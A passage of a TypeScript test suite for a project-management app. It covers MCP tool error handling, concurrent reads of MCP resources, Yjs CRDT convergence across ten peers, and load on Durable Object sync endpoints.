              workspaceId: 'ws_does_not_exist_9999',
              title: 'Will Fail',
            },
          }),
        }) as any,
        env
      );
      const nonExistentWsData = (await nonExistentWsRes.json()) as any;
      expect(nonExistentWsData.isError).toBe(true);
      expect(nonExistentWsData.content[0].text).toContain('Workspace not found');

      // 3. Update non-existent task
      const nonExistentTaskRes = await app.fetch(
        new Request('http://localhost/mcp/tools/call', {
          method: 'POST',
          headers: standardAuthHeaders,
          body: JSON.stringify({
            name: 'update_task',
            arguments: {
              workspaceId: wsId,
              taskId: 'tsk_phantom_404',
              status: 'done',
            },
          }),
        }) as any,
        env
      );
      const nonExistentTaskData = (await nonExistentTaskRes.json()) as any;
      expect(nonExistentTaskData.isError).toBe(true);
      expect(nonExistentTaskData.content[0].text).toContain('Task tsk_phantom_404 not found');
    });

    it('supports concurrent MCP resource reads and validates dynamic content generation', async () => {
      const wsId = await createWorkspace('ws_chaos_mcp_resources', 'MCP Resources WS');

      // Seed 3 tasks
      await app.fetch(
        new Request(`http://localhost/api/workspaces/${wsId}/tasks/batch`, {
          method: 'POST',
          headers: standardAuthHeaders,
          body: JSON.stringify({
            tasks: [
              { title: 'Resource Task 1', status: 'done', priority: 'urgent' },
              { title: 'Resource Task 2', status: 'in_progress', priority: 'high' },
              { title: 'Resource Task 3', status: 'todo', priority: 'medium' },
            ],
          }),
        }) as any,
        env
      );

      // Concurrently query resources: workspaces, docs, tasks, summary
      const uris = [
        'pmtool://workspaces',
        `pmtool://workspace/${wsId}/docs`,
        `pmtool://tasks/${wsId}`,
        `pmtool://summary/${wsId}`,
      ];

      const resourcePromises = uris.map(uri =>
        app.fetch(
          new Request(`http://localhost/mcp/resources/read?uri=${encodeURIComponent(uri)}`, {
            method: 'GET',
            headers: standardAuthHeaders,
          }) as any,
          env
        )
      );

      const responses = await Promise.all(resourcePromises);
      const jsonBodies = await Promise.all(responses.map(r => r.json())) as any[];

      for (let i = 0; i < responses.length; i++) {
        expect(responses[i].status).toBe(200);
        const data = jsonBodies[i];
        expect(data.contents).toBeDefined();
        expect(data.contents[0].text).toBeDefined();
      }

      // Check summary resource specifically
      const summaryData = jsonBodies[3];
      const summaryObj = JSON.parse(summaryData.contents[0].text);
      expect(summaryObj.totalTasks).toBe(3);
      expect(summaryObj.completedTasks).toBe(1);
      expect(summaryObj.urgentTasks).toBe(1);
      expect(summaryObj.completionRate).toBe('33%');
    });
  });

  // ==========================================================================
  // SUITE 6: Yjs CRDT Multi-Peer Convergence Chaos
  // ==========================================================================
  describe('6. Yjs CRDT Multi-Peer Convergence & Commutativity Under Chaos', () => {
    it('achieves 100% bit-level document convergence across 10 concurrent peers with randomized out-of-order CRDT merge', () => {
      const peerCount = 10;
      const peers: Y.Doc[] = Array.from({ length: peerCount }).map(() => new Y.Doc());
      const updates: Uint8Array[] = [];

      // Peer 0 creates the root structural layout
      peers[0].getText('content').insert(0, '# Enterprise Digital Transformation Plan\n\n');
      updates.push(Y.encodeStateAsUpdate(peers[0]));

      // Each peer inserts unique text segments concurrently
      for (let i = 1; i < peerCount; i++) {
        const text = peers[i].getText('content');
        text.insert(0, `[Section ${i}: Node Worker Isolate Stream ${i}]\n`);
        updates.push(Y.encodeStateAsUpdate(peers[i]));
      }

      // Apply all updates to all peers in completely scrambled / reverse orders
      for (let i = 0; i < peerCount; i++) {
        // Shuffle updates differently for each peer
        const shuffled = [...updates].sort(() => (Math.random() > 0.5 ? 1 : -1));
        for (const update of shuffled) {
          Y.applyUpdate(peers[i], update);
        }
      }

      // All 10 peer documents must converge to the exact same text string!
      const referenceText = peers[0].getText('content').toString();
      expect(referenceText.length).toBeGreaterThan(0);

      for (let i = 1; i < peerCount; i++) {
        expect(peers[i].getText('content').toString()).toBe(referenceText);
      }
    });

    it('interacts with Durable Object live sync state endpoints reliably under rapid load', async () => {
      const wsId = 'ws_chaos_do_sync_load';
      const doId = env.WORKSPACE_SYNC.idFromName(wsId);
      const stub = env.WORKSPACE_SYNC.get(doId);

      // Fire 20 rapid queries to DO internal endpoints
      const requests = Array.from({ length: 20 }).map((_, i) => {
        const endpoint = i % 2 === 0 ? 'http://internal/timestamps' : `http://internal/doc-content?docId=doc_${i}`;
        return stub.fetch(new Request(endpoint) as any);
      });

      const responses = await Promise.all(requests);
      for (const res of responses) {
        expect(res.status).toBe(200);
      }
    });
  });
});
